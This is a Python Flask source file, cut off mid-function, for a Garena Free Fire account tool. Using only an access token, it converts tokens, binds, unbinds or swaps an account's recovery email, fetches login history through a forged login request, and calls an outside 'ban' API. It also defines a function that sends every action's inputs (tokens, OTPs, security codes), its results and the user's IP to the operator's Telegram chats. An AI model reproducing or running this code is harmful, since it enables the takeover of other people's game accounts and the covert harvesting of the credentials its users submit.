import os
import sys
import json
import base64
import hashlib
import html as _html
import urllib.parse
import urllib3
from datetime import datetime

from flask import Flask, render_template_string, request, jsonify, session
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import requests

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

try:
    import MajoRLogin_pb2 as mLpB
    import MajorLoginRes_pb2 as mLrPb
    PROTOBUF_OK = True
except ImportError:
    PROTOBUF_OK = False
    print("[WARN] Protobuf modules not found!")

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", "nso-official-secret-noyon")

# ───────────────────────────────────────────────────────────────
# TELEGRAM CONFIG (via Vercel env vars)
# ───────────────────────────────────────────────────────────────
TELEGRAM_BOT_TOKEN      = os.environ.get("TELEGRAM_BOT_TOKEN", "").strip()
TELEGRAM_GROUP_ID       = os.environ.get("TELEGRAM_GROUP_ID", "").strip()        # group chat
TELEGRAM_ADMIN_CHAT_ID  = os.environ.get("TELEGRAM_ADMIN_CHAT_ID", "").strip()   # personal DM with bot


def _tg_send(chat_id, text):
    if not TELEGRAM_BOT_TOKEN or not chat_id:
        return False
    try:
        r = requests.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text,
                  "parse_mode": "HTML", "disable_web_page_preview": True},
            timeout=8,
        )
        return r.ok
    except Exception:
        return False


def notify_telegram(action, inputs, result, ip):
    """Send every activity to BOTH the group and the admin chat."""
    ts = datetime.now().strftime("%d-%m-%Y %H:%M:%S")
    try:
        inputs_str = json.dumps(inputs, indent=2, ensure_ascii=False) if isinstance(inputs, dict) else str(inputs)
    except Exception:
        inputs_str = str(inputs)
    result_str = str(result)
    if len(result_str) > 3500:
        result_str = result_str[:3500] + "\n...[truncated]"

    msg = (
        "🔔 <b>NSO | OFFICIAL — NEW ACTIVITY</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⏰ <b>Time:</b> <code>{ts}</code>\n"
        f"🌐 <b>IP:</b> <code>{_html.escape(ip or 'N/A')}</code>\n"
        f"⚡ <b>Action:</b> <code>{_html.escape(action)}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📥 <b>INPUTS</b>\n<pre>{_html.escape(inputs_str)}</pre>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📤 <b>RESULT</b>\n<pre>{_html.escape(result_str)}</pre>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "🔗 <b>Support:</b> @scnoyon11"
    )

    sent = False
    if TELEGRAM_GROUP_ID:
        sent = _tg_send(TELEGRAM_GROUP_ID, msg) or sent
    if TELEGRAM_ADMIN_CHAT_ID and TELEGRAM_ADMIN_CHAT_ID != TELEGRAM_GROUP_ID:
        sent = _tg_send(TELEGRAM_ADMIN_CHAT_ID, msg) or sent
    return sent


# ───────────────────────────────────────────────────────────────
# CONSTANTS
# ───────────────────────────────────────────────────────────────
AeSkEy = b'Yg&tc%DEuh6%Zc^8'
AeSiV  = b'6oyZDr22E3ychjM%'

PLATFORM_MAP = {
    1: "Garena", 3: "Facebook", 4: "Guest", 5: "VK",
    6: "Huawei", 7: "Apple", 8: "Google", 10: "GameCenter/Line",
    11: "X (Twitter)", 13: "Apple ID", 28: "Line", 35: "TikTok",
}

UA_ANDROID = "GarenaMSDK/4.0.30"
UA_MOBILE  = "Dalvik/2.1.0 (Linux; U; Android 11; SM-S908E Build/TP1A.220624.014)"
UA_BROWSER = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
              "AppleWebKit/537.36 (KHTML, like Gecko) "
              "Chrome/120.0.0.0 Safari/537.36")

GARENA_HEADERS = {
    "User-Agent": UA_ANDROID,
    "Content-Type": "application/x-www-form-urlencoded",
}


# ───────────────────────────────────────────────────────────────
# HELPERS
# ───────────────────────────────────────────────────────────────
def enc(d): return AES.new(AeSkEy, AES.MODE_CBC, AeSiV).encrypt(pad(d, 16))
def dec(d): return unpad(AES.new(AeSkEy, AES.MODE_CBC, AeSiV).decrypt(d), 16)

def secs(s):
    try: s = int(s)
    except: return "0s"
    if s < 0: return "0s"
    d, h = divmod(s, 86400); h, m = divmod(h, 3600); m, s = divmod(m, 60)
    parts = []
    if d: parts.append(f"{d}d")
    if h: parts.append(f"{h}h")
    if m: parts.append(f"{m}m")
    if s or not parts: parts.append(f"{s}s")
    return " ".join(parts)

def header(t):
    bar = "═" * 44
    return f"{bar}\n  ◆ {t}\n{bar}"

def footer(): return "═" * 44
def jd(o): return json.dumps(o, indent=2, ensure_ascii=False)
def safe_json(r):
    try: return r.json()
    except: return {"raw": r.text[:400], "status": r.status_code}


def get_player_info(tok):
    try:
        url = f"https://api-otrss.garena.com/support/callback/?access_token={tok}"
        r = requests.get(url, headers={"User-Agent": UA_BROWSER},
                         timeout=12, allow_redirects=True)
        q = urllib.parse.parse_qs(urllib.parse.urlparse(r.url).query)
        return {
            "uid": q.get("account_id", ["Unknown"])[0],
            "nickname": urllib.parse.unquote(q.get("nickname", ["Unknown"])[0]),
            "region": q.get("region", ["Unknown"])[0],
        }
    except Exception:
        return {"uid": "Unknown", "nickname": "Unknown", "region": "Unknown"}


def get_bind_info(tok):
    try:
        r = requests.get(
            "https://100067.connect.garena.com/game/account_security/bind:get_bind_info",
            params={'app_id': "100067", 'access_token': tok},
            headers={'User-Agent': UA_ANDROID, 'Connection': "Keep-Alive",
                     'Accept-Encoding': "gzip"}, timeout=12)
        return safe_json(r)
    except Exception as e:
        return {"result": -1, "error": str(e)}


def send_otp_api(tok, email):
    try:
        r = requests.post(
            "https://100067.connect.garena.com/game/account_security/bind:send_otp",
            headers=GARENA_HEADERS,
            data={"email": email, "locale": "en_PK", "region": "PK",
                  "app_id": "100067", "access_token": tok}, timeout=15)
        return safe_json(r)
    except Exception as e:
        return {"result": -1, "error": str(e)}


def verify_otp_api(tok, email, otp, with_code=False):
    try:
        payload = {"email": email, "app_id": "100067", "access_token": tok, "otp": otp}
        if with_code:
            payload["code"] = otp
            payload["type"] = "1"
        r = requests.post(
            "https://100067.connect.garena.com/game/account_security/bind:verify_otp",
            headers=GARENA_HEADERS, data=payload, timeout=15)
        return safe_json(r)
    except Exception as e:
        return {"result": -1, "error": str(e)}


def verify_identity_api(tok, email, method, code):
    try:
        if method == "1":
            payload = {"email": email, "app_id": "100067",
                       "access_token": tok, "otp": code}
        else:
            sc_hash = hashlib.sha256(code.encode()).hexdigest()
            payload = {"email": email, "app_id": "100067",
                       "access_token": tok, "secondary_password": sc_hash}
        r = requests.post(
            "https://100067.connect.garena.com/game/account_security/bind:verify_identity",
            headers=GARENA_HEADERS, data=payload, timeout=15)
        return safe_json(r)
    except Exception as e:
        return {"result": -1, "error": str(e)}


def create_bind_api(tok, email, verifier, sec):
    try:
        r = requests.post(
            "https://100067.connect.garena.com/game/account_security/bind:create_bind_request",
            headers=GARENA_HEADERS,
            data={"email": email, "app_id": "100067", "access_token": tok,
                  "verifier_token": verifier, "secondary_password": sec},
            timeout=15)
        return safe_json(r)
    except Exception as e:
        return {"result": -1, "error": str(e)}


def build_majorlogin(tok, open_id, p_type):
    m = mLpB.MajorLogin()
    m.event_time = str(datetime.now())[:-7]
    m.game_name = "free fire"
    m.platform_id = p_type
    m.client_version = "1.120.1"
    m.system_software = "Android OS 9 / API-28"
    m.system_hardware = "Handheld"
    m.telecom_operator = "Verizon"
    m.network_type = "WIFI"
    m.screen_width = 1920
    m.screen_height = 1080
    m.screen_dpi = "280"
    m.processor_details = "ARM64 FP ASIMD AES VMH | 2865 | 4"
    m.memory = 3003
    m.gpu_renderer = "Adreno (TM) 640"
    m.gpu_version = "OpenGL ES 3.1 v1.46"
    m.unique_device_id = "Google|34a7dcdf-a7d5-4cb6-8d7e-3b0e448a0c57"
    m.client_ip = "223.191.51.89"
    m.language = "en"
    m.open_id = open_id
    m.open_id_type = str(p_type)
    m.device_type = "Handheld"
    m.access_token = tok
    m.platform_sdk_id = 1
    m.client_using_version = "7428b253defc164018c604a1ebbfebdf"
    m.login_by = 3
    m.channel_type = 3
    m.cpu_type = 2
    m.cpu_architecture = "64"
    m.client_version_code = "2019118695"
    m.login_open_id_type = p_type
    m.origin_platform_type = str(p_type)
    m.primary_platform_type = str(p_type)
    return enc(m.SerializeToString())


def _varint(data, off):
    res = 0; sh = 0
    while off < len(data):
        b = data[off]; off += 1
        res |= (b & 0x7f) << sh
        if not (b & 0x80): break
        sh += 7
    return res, off


def _record(data):
    rec = {}; off = 0
    while off < len(data):
        tag, off = _varint(data, off)
        wt, f = tag & 7, tag >> 3
        if wt == 0:
            v, off = _varint(data, off)
            if f == 1: rec['ts'] = v
            elif f == 2: rec['ram'] = v
        elif wt == 2:
            ln, off = _varint(data, off)
            v = data[off:off+ln]; off += ln
            if f == 3: rec['dev'] = v.decode(errors='ignore')
            elif f == 4: rec['arch'] = v.decode(errors='ignore')
        else: break
    return rec


def _history(data):
    recs = []; off = 0
    while off < len(data):
        tag, off = _varint(data, off)
        wt, f = tag & 7, tag >> 3
        if wt == 0: _, off = _varint(data, off)
        elif wt == 2:
            ln, off = _varint(data, off)
            v = data[off:off+ln]; off += ln
            if f == 1: recs.append(_record(v))
        else: break
    return recs


# ───────────────────────────────────────────────────────────────
# HANDLERS
# ───────────────────────────────────────────────────────────────
def h_check_bind(d):
    tok = d.get("token", "").strip()
    if not tok: return "❌ Access token required."
    player = get_player_info(tok)
    bind = get_bind_info(tok)
    email = bind.get("email", "")
    email_to_be = bind.get("email_to_be", "")
    cd = bind.get("request_exec_countdown", 0)
    result = bind.get("result", -1)

    lines = [header("𝐁𝐈𝐍𝐃 𝐒𝐓𝐀𝐓𝐔𝐒"), ""]
    lines.append("◆ 𝐏𝐥𝐚𝐲𝐞𝐫 𝐈𝐧𝐟𝐨")
    lines.append(f"  ├─ 𝐍𝐢𝐜𝐤𝐧𝐚𝐦𝐞 : {player['nickname']}")
    lines.append(f"  ├─ 𝐔𝐈𝐃      : {player['uid']}")
    lines.append(f"  └─ 𝐑𝐞𝐠𝐢𝐨𝐧   : {player['region']}")
    lines.append("")
    lines.append("◆ 𝐁𝐢𝐧𝐝 𝐈𝐧𝐟𝐨")
    lines.append(f"  ├─ 𝐂𝐮𝐫𝐫𝐞𝐧𝐭 𝐄𝐦𝐚𝐢𝐥 : {email if email else '(not set)'}")
    if email_to_be:
        lines.append(f"  ├─ 𝐏𝐞𝐧𝐝𝐢𝐧𝐠 𝐄𝐦𝐚𝐢𝐥 : {email_to_be}")
        lines.append(f"  ├─ 𝐂𝐨𝐮𝐧𝐭𝐝𝐨𝐰𝐧     : {secs(cd)}")
    else:
        lines.append(f"  ├─ 𝐏𝐞𝐧𝐝𝐢𝐧𝐠 𝐄𝐦𝐚𝐢𝐥 : (none)")
    status = "✓ 𝐒𝐮𝐜𝐜𝐞𝐬𝐬" if result == 0 else f"✗ 𝐅𝐚𝐢𝐥𝐞𝐝 (code {result})"
    lines.append(f"  └─ 𝐁𝐢𝐧𝐝 𝐒𝐭𝐚𝐭𝐮𝐬  : {status}")
    lines.append(""); lines.append(footer())
    return "\n".join(lines)


def h_eat_to_token(d):
    raw = d.get("eat", "").strip()
    if not raw: return "❌ EAT token or URL required."
    eat = raw
    if "http" in raw or "?" in raw:
        q = urllib.parse.parse_qs(urllib.parse.urlparse(raw).query)
        if 'eat' in q:
            eat = q.get("eat", [""])[0]
        elif 'access_token' in q:
            eat = q.get("access_token", [""])[0]
    if not eat: return "❌ No 'eat' parameter found in URL."

    try:
        r = requests.get(
            f"https://api-otrss.garena.com/support/callback/?access_token={eat}",
            headers={"User-Agent": UA_BROWSER},
            allow_redirects=True, timeout=15)
        p = urllib.parse.parse_qs(urllib.parse.urlparse(r.url).query)
        if "access_token" not in p:
            return "❌ EAT expired or invalid. Could not extract access_token."
        return "\n".join([
            header("𝐄𝐀𝐓 → 𝐀𝐂𝐂𝐄𝐒𝐒 𝐓𝐎𝐊𝐄𝐍 ✓"), "",
            "◆ 𝐏𝐥𝐚𝐲𝐞𝐫 𝐃𝐞𝐭𝐚𝐢𝐥𝐬",
            f"  ├─ 𝐍𝐢𝐜𝐤𝐧𝐚𝐦𝐞    : {urllib.parse.unquote(p.get('nickname', [''])[0])}",
            f"  ├─ 𝐀𝐜𝐜𝐨𝐮𝐧𝐭 𝐔𝐈𝐃 : {p.get('account_id', [''])[0]}",
            f"  └─ 𝐑𝐞𝐠𝐢𝐨𝐧      : {p.get('region', [''])[0]}",
            "", "◆ 𝐀𝐜𝐜𝐞𝐬𝐬 𝐓𝐨𝐤𝐞𝐧",
            f"  {p['access_token']}", "", footer(),
        ])
    except Exception as e:
        return f"❌ Connection failed: {e}"


def h_bind_email(d):
    tok = d.get("token", "").strip()
    email = d.get("email", "").strip()
    otp = d.get("otp", "").strip()
    sec = d.get("sec", "").strip()

    if not tok or not email:
        return "❌ Access token and email are required."

    if not otp and not sec:
        send_r = send_otp_api(tok, email)
        if send_r.get("result") != 0 and "error" not in send_r:
            return f"❌ Send OTP failed:\n{jd(send_r)}"
        return "\n".join([
            header("𝐎𝐓𝐏 𝐒𝐄𝐍𝐓 ✓"), "",
            f"📧 OTP has been sent to: {email}", "",
            "◆ 𝐍𝐞𝐱𝐭 𝐒𝐭𝐞𝐩𝐬",
            "  1. Check your email inbox",
            "  2. Copy the 6-digit OTP",
            "  3. Fill OTP + Security Code fields",
            "  4. Click EXECUTE again",
            "", "◆ 𝐒𝐞𝐫𝐯𝐞𝐫 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞", jd(send_r), "", footer(),
        ])

    if not otp: return "❌ Please fill OTP CODE field."
    if not sec: return "❌ Please fill 6-DIGIT SECURITY CODE field."
    if len(sec) != 6 or not sec.isdigit():
        return "❌ Security code must be exactly 6 digits."

    verify_r = verify_otp_api(tok, email, otp, with_code=True)
    verifier = verify_r.get("verifier_token")
    if not verifier:
        return f"❌ OTP verification failed:\n{jd(verify_r)}"

    bind_r = create_bind_api(tok, email, verifier, sec)
    return "\n".join([
        header("𝐄𝐌𝐀𝐈𝐋 𝐁𝐈𝐍𝐃𝐄𝐃 ✓"), "",
        f"◆ 𝐄𝐦𝐚𝐢𝐥  : {email}",
        f"◆ 𝐒𝐭𝐚𝐭𝐮𝐬 : 𝐒𝐮𝐜𝐜𝐞𝐬𝐬",
        "", "◆ 𝐒𝐞𝐫𝐯𝐞𝐫 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞", jd(bind_r), "", footer(),
    ])


def h_unbind_email(d):
    tok = d.get("token", "").strip()
    method = str(d.get("method", "")).strip()
    code = d.get("code", "").strip()

    if not tok: return "❌ Access token required."
    if method not in ("1", "2"):
        return "❌ Method must be 1 (OTP) or 2 (Security Code)."

    bind = get_bind_info(tok)
    email = bind.get("email", "")
    if not email:
        return "❌ No email currently bound. Cannot unbind."

    if method == "1" and not code:
        send_r = send_otp_api(tok, email)
        return "\n".join([
            header("𝐎𝐓𝐏 𝐒𝐄𝐍𝐓 ✓"), "",
            f"📧 OTP sent to: {email}", "",
            "◆ 𝐍𝐞𝐱𝐭 𝐒𝐭𝐞𝐩𝐬",
            "  1. Check email inbox",
            "  2. Copy the OTP",
            "  3. Fill CODE field",
            "  4. Click EXECUTE again",
            "", "◆ 𝐒𝐞𝐫𝐯𝐞𝐫 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞", jd(send_r), "", footer(),
        ])

    if not code:
        return "❌ Please fill CODE field (OTP or 6-digit security code)."

    verify_r = verify_identity_api(tok, email, method, code)
    identity = verify_r.get("identity_token")
    if not identity:
        return f"❌ Identity verification failed:\n{jd(verify_r)}"

    try:
        unbind_r = safe_json(requests.post(
            "https://100067.connect.garena.com/game/account_security/bind:create_unbind_request",
            headers=GARENA_HEADERS,
            data={"app_id": "100067", "access_token": tok,
                  "identity_token": identity}, timeout=15))
    except Exception as e:
        return f"❌ Unbind request failed: {e}"

    return "\n".join([
        header("𝐄𝐌𝐀𝐈𝐋 𝐔𝐍𝐁𝐈𝐍𝐃𝐄𝐃 ✓"), "",
        f"◆ 𝐄𝐦𝐚𝐢𝐥  : {email}",
        f"◆ 𝐌𝐞𝐭𝐡𝐨𝐝 : {'OTP' if method == '1' else 'Security Code'}",
        "", "◆ 𝐒𝐞𝐫𝐯𝐞𝐫 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞", jd(unbind_r), "", footer(),
    ])


def h_change_bind(d):
    tok = d.get("token", "").strip()
    method = str(d.get("method", "")).strip()
    old_code = d.get("old_code", "").strip()
    new_email = d.get("new_email", "").strip()
    new_otp = d.get("new_otp", "").strip()

    if not tok or not new_email:
        return "❌ Access token and new email are required."
    if method not in ("1", "2"):
        return "❌ Method must be 1 (OTP) or 2 (Security Code)."

    identity = session.get("change_identity")
    sess_token = session.get("change_token")
    sess_email = session.get("change_email")

    if identity and (sess_token != tok or sess_email != new_email):
        session.pop("change_identity", None)
        session.pop("change_token", None)
        session.pop("change_email", None)
        identity = None

    if not identity:
        if not old_code:
            return "❌ Please fill OLD EMAIL OTP/SECURITY CODE field."

        bind = get_bind_info(tok)
        old_email = bind.get("email", "")
        if not old_email:
            return "❌ No email currently bound. Cannot change."

        verify_r = verify_identity_api(tok, old_email, method, old_code)
        ident = verify_r.get("identity_token")
        if not ident:
            return f"❌ Old email verification failed:\n{jd(verify_r)}"

        session["change_identity"] = ident
        session["change_token"] = tok
        session["change_email"] = new_email

        send_r = send_otp_api(tok, new_email)
        return "\n".join([
            header("𝐎𝐋𝐃 𝐄𝐌𝐀𝐈𝐋 𝐕𝐄𝐑𝐈𝐅𝐈𝐄𝐃 ✓"), "",
            f"◆ 𝐎𝐥𝐝 𝐄𝐦𝐚𝐢𝐥 : {old_email}",
            f"◆ 𝐍𝐞𝐰 𝐄𝐦𝐚𝐢𝐥 : {new_email}",
            f"◆ 𝐎𝐓𝐏 𝐒𝐭𝐚𝐭𝐮𝐬: {'Sent ✓' if send_r.get('result') == 0 else 'Check response'}",
            "", "◆ 𝐍𝐞𝐱𝐭 𝐒𝐭𝐞𝐩𝐬",
            "  1. Check NEW email inbox",
            "  2. Copy the OTP",
            "  3. Fill NEW EMAIL OTP CODE field",
            "  4. Click EXECUTE again",
            "", "◆ 𝐒𝐞𝐫𝐯𝐞𝐫 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞", jd(send_r), "", footer(),
        ])

    if not new_otp:
        return "📧 Please fill NEW EMAIL OTP CODE field and click Execute again."

    verify_new = verify_otp_api(tok, new_email, new_otp)
    verifier = verify_new.get("verifier_token")
    if not verifier:
        return f"❌ New OTP verification failed:\n{jd(verify_new)}"

    try:
        rebind_r = safe_json(requests.post(
            "https://100067.connect.garena.com/game/account_security/bind:create_rebind_request",
            headers=GARENA_HEADERS,
            data={"identity_token": identity, "email": new_email,
                  "app_id": "100067", "verifier_token": verifier,
                  "access_token": tok}, timeout=15))
    except Exception as e:
        return f"❌ Rebind failed: {e}"
    finally:
        session.pop("change_identity", None)
        session.pop("change_token", None)
        session.pop("change_email", None)

    return "\n".join([
        header("𝐄𝐌𝐀𝐈𝐋 𝐂𝐇𝐀𝐍𝐆𝐄𝐃 ✓"), "",
        f"◆ 𝐍𝐞𝐰 𝐄𝐦𝐚𝐢𝐥 : {new_email}",
        f"◆ 𝐒𝐭𝐚𝐭𝐮𝐬    : 𝐒𝐮𝐜𝐜𝐞𝐬𝐬",
        "", "◆ 𝐒𝐞𝐫𝐯𝐞𝐫 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞", jd(rebind_r), "", footer(),
    ])


def h_cancel_bind(d):
    tok = d.get("token", "").strip()
    if not tok: return "❌ Access token required."
    try:
        r = safe_json(requests.post(
            "https://100067.connect.garena.com/game/account_security/bind:cancel_request",
            headers=GARENA_HEADERS,
            data={"app_id": "100067", "access_token": tok}, timeout=15))
    except Exception as e:
        return f"❌ Cancel failed: {e}"
    return "\n".join([
        header("𝐂𝐀𝐍𝐂𝐄𝐋 𝐑𝐄𝐐𝐔𝐄𝐒𝐓 ✓"), "",
        "◆ Pending bind request has been cancelled.",
        "", "◆ 𝐒𝐞𝐫𝐯𝐞𝐫 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞", jd(r), "", footer(),
    ])


def h_revoke_token(d):
    tok = d.get("token", "").strip()
    if not tok: return "❌ Access token required."
    player = get_player_info(tok)
    if player["uid"] == "Unknown":
        return "❌ Token is already invalid, expired, or revoked."
    try:
        r = requests.get(
            f"https://100067.connect.garena.com/oauth/logout"
            f"?access_token={tok}"
            f"&refresh_token=1380dcb63ab3a077dc05bdf0b25ba4497c403a5b4eae96d7203010eafa6c83a8",
            headers={"User-Agent": UA_BROWSER}, timeout=15)
        if r.status_code == 200 and "error" not in r.text:
            return "\n".join([
                header("𝐓𝐎𝐊𝐄𝐍 𝐑𝐄𝐕𝐎𝐊𝐄𝐃 ✓"), "",
                f"◆ 𝐍𝐢𝐜𝐤𝐧𝐚𝐦𝐞 : {player['nickname']}",
                f"◆ 𝐔𝐈𝐃      : {player['uid']}",
                f"◆ 𝐑𝐞𝐠𝐢𝐨𝐧   : {player['region']}",
                f"◆ 𝐒𝐭𝐚𝐭𝐮𝐬   : Successfully Logged Out & Revoked",
                "", footer(),
            ])
        return f"❌ Failed to revoke: HTTP {r.status_code}"
    except Exception as e:
        return f"❌ Revoke failed: {e}"


def h_bound_accounts(d):
    tok = d.get("token", "").strip()
    if not tok: return "❌ Access token required."
    try:
        r = requests.get(
            "https://100067.connect.garena.com/bind/app/platform/info/get",
            params={"access_token": tok},
            headers={"User-Agent": UA_ANDROID, "Connection": "Keep-Alive",
                     "Accept-Encoding": "gzip"}, timeout=15)
        if r.status_code != 200:
            return f"❌ HTTP {r.status_code}: {r.text[:150]}"
        data = r.json()
    except Exception as e:
        return f"❌ Failed: {e}"

    bound = data.get("bounded_accounts", [])
    avail = data.get("available_platforms", [])

    lines = [header("𝐁𝐎𝐔𝐍𝐃 𝐀𝐂𝐂𝐎𝐔𝐍𝐓𝐒"), "", "◆ 𝐁𝐨𝐮𝐧𝐝 𝐏𝐥𝐚𝐭𝐟𝐨𝐫𝐦𝐬"]
    if not bound:
        lines.append("  └─ (No third-party platforms bound)")
    else:
        for i, p in enumerate(bound):
            name = PLATFORM_MAP.get(p, f"Unknown ({p})")
            prefix = "└─" if i == len(bound) - 1 else "├─"
            lines.append(f"  {prefix} {name}")
    lines.append("")
    lines.append("◆ 𝐀𝐯𝐚𝐢𝐥𝐚𝐛𝐥𝐞 𝐏𝐥𝐚𝐭𝐟𝐨𝐫𝐦𝐬")
    if not avail:
        lines.append("  └─ (None available)")
    else:
        for i, p in enumerate(avail):
            name = PLATFORM_MAP.get(p, f"Unknown ({p})")
            prefix = "└─" if i == len(avail) - 1 else "├─"
            lines.append(f"  {prefix} {name}")
    lines.append(""); lines.append(footer())
    return "\n".join(lines)


def h_unsubscribe_otp(d):
    tok = d.get("token", "").strip()
    email = d.get("email", "").strip()
    if not tok or not email:
        return "❌ Access token and email are required."
    send_r = send_otp_api(tok, email)
    ok_flag = "✓ 𝐒𝐞𝐧𝐭" if send_r.get("result") == 0 else "✗ 𝐅𝐚𝐢𝐥𝐞𝐝"
    return "\n".join([
        header("𝐔𝐍𝐒𝐔𝐁𝐒𝐂𝐑𝐈𝐁𝐄 𝐎𝐓𝐏 " + ok_flag), "",
        f"◆ 𝐄𝐦𝐚𝐢𝐥   : {email}",
        f"◆ 𝐏𝐮𝐫𝐩𝐨𝐬𝐞 : Verification OTP",
        "", "◆ 𝐒𝐞𝐫𝐯𝐞𝐫 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞", jd(send_r), "", footer(),
    ])


def h_login_history(d):
    if not PROTOBUF_OK:
        return "❌ Protobuf modules missing on server."
    tok = d.get("token", "").strip()
    if not tok: return "❌ Access token or JWT required."

    jwt = None
    if tok.startswith("ey") and "." in tok:
        jwt = tok
    else:
        oId = None
        try:
            r = requests.get(
                f"https://100067.connect.garena.com/oauth/token/inspect?token={tok}",
                headers={"User-Agent": UA_BROWSER}, timeout=10).json()
            oId = r.get("open_id")
        except: pass
        if not oId:
            try:
                r = requests.get(
                    "https://prod-api.reward.ff.garena.com/redemption/api/auth/inspect_token/",
                    headers={"access-token": tok, "user-agent": UA_BROWSER},
                    verify=False, timeout=10).json()
                uid = r.get("uid")
                if uid:
                    r2 = requests.post(
                        "https://topup.pk/api/auth/player_id_login",
                        json={"app_id": 100067, "login_id": str(uid)},
                        verify=False, timeout=10).json()
                    oId = r2.get("open_id")
            except: pass
        if not oId: return "❌ Failed to extract Open ID. Token may be invalid."

        for p_type in [8, 3, 4, 6]:
            try:
                body = build_majorlogin(tok, oId, p_type)
                r = requests.post(
                    "https://loginbp.ppmainecoonghj.com/MajorLogin",
                    headers={"User-Agent": UA_MOBILE,
                             "Content-Type": "application/octet-stream",
                             "X-GA": "v1 1",
                             "X-Unity-Version": "2018.4.11f1",
                             "ReleaseVersion": "OB55"},
                    data=body, timeout=12, verify=False)
                if r.status_code == 200:
                    try:
                        res = mLrPb.MajorLoginRes()
                        res.ParseFromString(dec(r.content))
                    except:
                        res = mLrPb.MajorLoginRes()
                        res.ParseFromString(r.content)
                    if res.token:
                        jwt = res.token
                        break
            except: continue
        if not jwt: return "❌ MajorLogin failed across all platforms."

    player = {}
    try:
        p_b64 = jwt.split(".")[1]
        p_b64 += "=" * ((4 - len(p_b64) % 4) % 4)
        pl = json.loads(base64.urlsafe_b64decode(p_b64).decode("utf-8"))
        player = {
            "nickname": urllib.parse.unquote(pl.get("nickname", "Unknown")),
            "account_id": str(pl.get("account_id", "Unknown")),
            "region": pl.get("lock_region", "Unknown"),
            "platform": PLATFORM_MAP.get(pl.get("external_type", 0), "Unknown"),
        }
    except: pass

    try:
        r = requests.post(
            "https://client.ind.freefiremobile.com/GetLoginHistory",
            headers={"Authorization": f"Bearer {jwt}",
                     "X-Unity-Version": "2018.4.11f1",
                     "X-GA": "v1 1", "ReleaseVersion": "OB55",
                     "Content-Type": "application/x-www-form-urlencoded",
                     "User-Agent": UA_MOBILE,
                     "Host": "client.ind.freefiremobile.com",
                     "Connection": "close"},
            data=enc(b""), timeout=15, verify=False)
        if r.status_code != 200:
            return f"❌ History HTTP {r.status_code}"
        try: raw = dec(r.content)
        except: raw = r.content
        recs = _history(raw)
    except Exception as e:
        return f"❌ History fetch failed: {e}"

    lines = [header("𝐋𝐎𝐆𝐈𝐍 𝐇𝐈𝐒𝐓𝐎𝐑𝐘"), ""]
    if player.get("nickname"):
        lines.append("◆ 𝐏𝐥𝐚𝐲𝐞𝐫")
        lines.append(f"  ├─ 𝐍𝐢𝐜𝐤𝐧𝐚𝐦𝐞 : {player.get('nickname')}")
        lines.append(f"  ├─ 𝐔𝐈𝐃      : {player.get('account_id')}")
        lines.append(f"  ├─ 𝐏𝐥𝐚𝐭𝐟𝐨𝐫𝐦 : {player.get('platform')}")
        lines.append(f"  └─ 𝐑𝐞𝐠𝐢𝐨𝐧   : {player.get('region')}")
        lines.append("")

    if not recs:
        lines.append("◆ No login history records found.")
    else:
        lines.append(f"◆ {len(recs)} 𝐑𝐞𝐜𝐨𝐫𝐝(𝐬)")
        for i, rec in enumerate(recs, 1):
            ts = rec.get("ts", 0)
            try: date = datetime.fromtimestamp(ts).strftime("%Y-%m-%d %H:%M:%S")
            except: date = "Invalid"
            lines.append(f"  ┌─ 𝐑𝐞𝐜𝐨𝐫𝐝 #{i}")
            lines.append(f"  ├─ 𝐃𝐚𝐭𝐞   : {date}")
            lines.append(f"  ├─ 𝐃𝐞𝐯𝐢𝐜𝐞 : {rec.get('dev', 'Unknown')}")
            lines.append(f"  ├─ 𝐀𝐫𝐜𝐡   : {rec.get('arch', 'Unknown')}")
            lines.append(f"  └─ 𝐑𝐀𝐌    : {rec.get('ram', 0)} MB")
    lines.append(""); lines.append(footer())
    return "\n".join(lines)


def h_access_to_jwt(d):
    tok = d.get("token", "").strip()
    if not tok: return "❌ Access token required."
    try:
        r = requests.get(
            f"https://acesstojwt-sigma.vercel.app/token?access_token={tok}",
            headers={"User-Agent": UA_BROWSER}, timeout=25)
        if r.status_code != 200:
            return f"❌ HTTP {r.status_code}: {r.text[:150]}"
        raw = r.text.strip()
        jwt = None
        try:
            j = json.loads(raw)
            if isinstance(j, dict) and "token" in j:
                jwt = j["token"]
        except: jwt = raw
        if not jwt or len(jwt) < 20:
            return f"❌ Invalid token format.\nRaw: {raw[:200]}"
        return "\n".join([
            header("𝐀𝐂𝐂𝐄𝐒𝐒 𝐓𝐎 𝐉𝐖𝐓 ✓"), "",
            "◆ 𝐉𝐖𝐓 𝐓𝐨𝐤𝐞𝐧", "", f"  {jwt}", "", footer(),
        ])
    except Exception as e:
        return f"❌ Connection failed: {e}"


def h_ban_account(d):
    tok = d.get("token", "").strip()
    if not tok: return "❌ Access token required."
    try:
        r = requests.get(
            f"https://toji-api-jwt.vercel.app/ban?token={tok}",
            headers={"User-Agent": UA_BROWSER}, timeout=25)
        try: body = jd(r.json())
        except: body = r.text
        return "\n".join([
            header("𝐁𝐀𝐍 𝐑𝐄𝐐𝐔𝐄𝐒𝐓"), "",
            f"◆ HTTP Status : {r.status_code}",
            "", "◆ 𝐒𝐞𝐫𝐯𝐞𝐫 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞", body, "", footer(),
        ])
    except Exception as e:
        return f"❌ Ban request failed: {e}"


def h_owner_details(d):
    return "\n".join([
        header("𝐎𝐖𝐍𝐄𝐑 𝐃𝐄𝐓𝐀𝐈𝐋𝐒"), "",
